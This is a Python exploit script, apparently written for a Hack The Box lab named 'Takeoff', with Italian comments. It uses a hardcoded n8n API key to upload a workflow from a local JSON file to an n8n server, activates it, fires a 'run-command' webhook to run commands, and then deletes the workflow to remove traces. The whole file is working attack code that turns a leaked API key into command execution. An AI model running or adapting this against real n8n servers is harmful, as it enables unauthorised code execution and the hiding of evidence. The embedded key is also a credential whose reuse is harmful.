import requests
import argparse
import json

def AcquisisciArgomenti():
    parser=argparse.ArgumentParser(description="Takeoff HTB - interazione con N8N")

    parser.add_argument("--exploit",action="store_true",help="flag per attivare l'exploit")

    argomenti=parser.parse_args()
    return argomenti

# funzione per aprire il file JSON
def ApriFile():
    try:
        with open("/tmp/execute_command_node.json","r") as file:
            print("[+] file aperto")
            payload=file.read()
            return payload
    except Exception as e:
        print(f"[X] errore file: {e}")
        return None

# funzione per formattare la risposta JSON
def FormattaRispostaJson(richiesta):
    try:
        richiesta_json=richiesta.json()
        richiesta_formattata=json.dumps(richiesta_json,indent=4,ensure_ascii=True)
        return richiesta_formattata
    except:
        return None

# funzione che estrae il Workflow ID dalla risposta
def estrai_workflow_id(response_data):
    """
    Estrae l'ID del workflow dalla risposta JSON di n8n.
    Accetta sia una stringa JSON (es. response.text) sia un dict già parsato (es. response.json()).
    """
    if isinstance(response_data, str):
        data = json.loads(response_data)
    elif isinstance(response_data, dict):
        data = response_data
    else:
        raise TypeError("response_data deve essere una stringa JSON o un dict.")

    # Caso 1: risposta diretta della POST /api/v1/workflows -> {"id": "ZiUet7JKnyMD6cKb", ...}
    if "id" in data and data["id"]:
        return data["id"]

    # Caso 2: risposta avvolta in "data" -> {"data": [{"id": "..."}, ...]} o {"data": {"id": "..."}}
    if "data" in data:
        inner = data["data"]
        if isinstance(inner, list) and len(inner) > 0 and "id" in inner[0]:
            return inner[0]["id"]
        if isinstance(inner, dict) and "id" in inner:
            return inner["id"]

    raise KeyError("Campo 'id' non trovato nella risposta.")

def Exploit(url,header):
    endpoint="/api/v1/workflows"
    url_workflow=f"{url}{endpoint}"
    crea_workflow=ApriFile()
    # se il file JSON con il Workflow non c'è ferma il tool
    if crea_workflow is None:
        print("[X] errore exploit")
        return
    richiesta=requests.post(url=url_workflow,headers=header,timeout=5,data=crea_workflow)
    risposta_formattata=FormattaRispostaJson(richiesta=richiesta)
    # estrai l'id del Workflow dalla risposta
    id=estrai_workflow_id(risposta_formattata)
    print(f"[*] ID Workflow: {id}")
    # URL per attivare il workflow
    attiva=f"{url}{endpoint}/{id}/activate"
    # attiva il Workflow
    requests.post(url=attiva,timeout=5,headers=header)
    # URL per attivare il workflow tramite Webhook
    run=f"{url}/webhook/run-command"
    richiesta_run=requests.post(url=run,timeout=5,headers=header)
    url_delete=f"{url}{endpoint}/{id}"
    requests.delete(url=url_delete,headers=header,timeout=5)
    return richiesta_run

def main():
    argomenti=AcquisisciArgomenti()
    # chiave API di n8n
    N8N_API_KEY="eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIwNzU4NzZmZS05ZDVjLTRlYzMtOWZmZS1lMTE1OWJiNzkwZWEiLCJpc3MiOiJuOG4iLCJhdWQiOiJwdWJsaWMtYXBpIiwianRpIjoiYTRhZjI4MDQtNjlhYS00NzRkLWEyMTYtMDk5ZTRmZWJkZGJmIiwiaWF0IjoxNzg4MTk1NzEzfQ.RwDUTt7IRDTD9xjc944ioBnth2fupQtsimazdzLzAOo"

    # servizio interno fissato come variabile
    url="http://localhost"
    porta=5678
    # argomenti diamici
    endpoint="/api/v1/workflows"
    flag_exploit=argomenti.exploit

    target=f"{url}:{porta}{endpoint}"
    attiva_webhook=f"{url}:{porta}"

    # header necessario per interagire con le API
    header={
        "Content-Type": "application/json",
        "X-N8N-API-KEY": N8N_API_KEY
    }

    if flag_exploit==True:
        print("[!] ATTENZIONE! il flag EXPLOIT è attivo")
        richiesta=Exploit(url=attiva_webhook,header=header)
    else:
        richiesta=requests.get(url=target,headers=header,timeout=5)

    if richiesta.status_code>=200 and richiesta.status_code<=299:
        print("[+] richiesta accettata correttamente")
    else:
        print("[X] exploit non riuscito")
    print(f"[*] codice risposta: {richiesta.status_code}")
    print(f"[*] {richiesta.request.method} verso {richiesta.request.url}")
    richiesta_formattata=FormattaRispostaJson(richiesta=richiesta)
    print(richiesta_formattata)
    
if __name__=="__main__":
    main()